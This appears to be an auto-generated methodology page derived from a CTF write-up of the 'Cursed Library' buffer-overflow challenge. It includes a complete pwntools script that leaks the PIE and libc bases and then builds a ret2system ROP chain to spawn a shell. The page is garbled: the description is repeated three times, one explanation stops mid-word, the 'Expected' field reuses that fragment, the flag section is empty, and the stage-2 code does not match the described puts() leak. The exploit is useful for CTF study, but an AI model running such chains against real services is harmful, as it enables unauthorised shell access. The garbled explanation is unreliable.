# Cursed Library

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-793E7EC4D3231820`
> Repository: Gems52/deadface-ctf-2026-writeups
> Original path: writeups/pwn/cursed-library.md
> Source: https://github.com/Gems52/deadface-ctf-2026-writeups/blob/ea9f891a7b86244656e60ddbad81cf3c8d8fe231/writeups/pwn/cursed-library.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `buffer_overflow`
**Platform:** Unknown
**Difficulty:** 

## Description

A 64-bit Linux ELF binary ("Cursed Library") simulates a library menu where the player can peruse, checkout, or leave. The goal is to read a protected file, Necronomicon.txt, which the program explicitly refuses to open through its normal menu.

## Concept

A 64-bit Linux ELF binary ("Cursed Library") simulates a library menu where the player can peruse, checkout, or leave. The goal is to read a protected file, Necronomicon.txt, which the program explicitly refuses to open through its normal menu.

## Objective

A 64-bit Linux ELF binary ("Cursed Library") simulates a library menu where the player can peruse, checkout, or leave. The goal is to read a protected file, Necronomicon.txt, which the program explicitly refuses to open through its normal menu.

## Validation Notes

Extracted from a public write-up; not independently executed. Static parse check: 2/2 snippets parsed; none executed.

## Indicators

- Step 1: Static triage
- Step 1: Static triage (command 2)
- Step 3: Building the exploit
- Flag

## Tools

python, pwntools, checksec, objdump, strings, file

## Phases

### analysis: Step 1: Static triage

The binary was checked for its protections before doing anything else: No stack canary meant a classic stack buffer overflow was in play. PIE being enabled meant addresses would need to be leaked at runtime rather than hard-coded.

```bash
file Cursed_Library
checksec --file=Cursed_Library
```

### analysis: Step 1: Static triage (command 2)

The binary was checked for its protections before doing anything else: No stack canary meant a classic stack buffer overflow was in play. PIE being enabled meant addresses would need to be leaked at runtime rather than hard-coded.

Documented artifact:
PIE:           Enabled
NX:            Enabled
RELRO:         Partial
Stack Canary:  None

### exploitation: Step 3: Building the exploit

Using pwntools, the exploit chain was built in three stages: 1. Leak the PIE base by sending the "BookOfTheDead" string and reading back the self-referential pointer leaked by the function. 2. Leak libc by overflowing the stack buffer with a ROP chain that calls puts() on a known GOT/PLT entry, then returns back into checkout() (re-entering the function directly, rather than returning into main()'s input loop, avoids corrupting the saved rbp that main() relies on for its own stack-relative addre

```python
from pwn import *

context.log_level = 'info'
context.arch = 'amd64'

elf = ELF('./Cursed_Library', checksec=False)
libc = ELF('./libc.so.6', checksec=False)
io = remote(HOST, PORT)
OFFSET = 104

def goto_checkout():
    io.recvuntil(b'>'); io.sendline(b'2'); io.recvuntil(b'open?')

# Stage 1: leak PIE base
goto_checkout()
io.sendline(b'BookOfTheDead')
io.recvuntil(b'make out: ')
pie_base = int(io.recvline(), 16) - elf.symbols['BookOfTheDead']

# Stage 2: leak libc base via puts()
goto_checkout()
necro_addr = pie_base + elf.symbols['Necronomicon']
checkout_addr = pie_base + elf.symbols['checkout']
io.sendline(b'A' * OFFSET + p64(necro_addr) + p64(checkout_addr))
io.recvuntil(b'puts(): ')
libc_base = int(io.recvline(), 16) - libc.symbols['puts']
io.recvuntil(b'open?')

# Stage 3: ret2system
pop_rdi = libc_base + next(libc.search(asm('pop rdi; ret')))
binsh = libc_base + next(libc.search(b'/bin/sh\x00'))
system = libc_base + libc.symbols['system']
ret_gadget = pie_base + 0x1ba0  # stack-alignment fixup

io.sendline(b'A' * OFFSET + p64(ret_gadget) + p64(pop_rdi) + p64(binsh) + p64(system))
io.interactive()  # $ cat Necronomicon.txt
```

**Expected:** returns back into checkout() (re-entering the function directly, rather than returning into main()'s input loop, avoids corrupting the saved rbp that main() relies on for its own stack-relative addressing).

### flag_recovery: Flag

← Back to index

Documented artifact:

## Source

- Repository: `Gems52/deadface-ctf-2026-writeups`
- Path: `writeups/pwn/cursed-library.md`
- Commit: `ea9f891a7b86244656e60ddbad81cf3c8d8fe231`
- URL: https://github.com/Gems52/deadface-ctf-2026-writeups/blob/ea9f891a7b86244656e60ddbad81cf3c8d8fe231/writeups/pwn/cursed-library.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
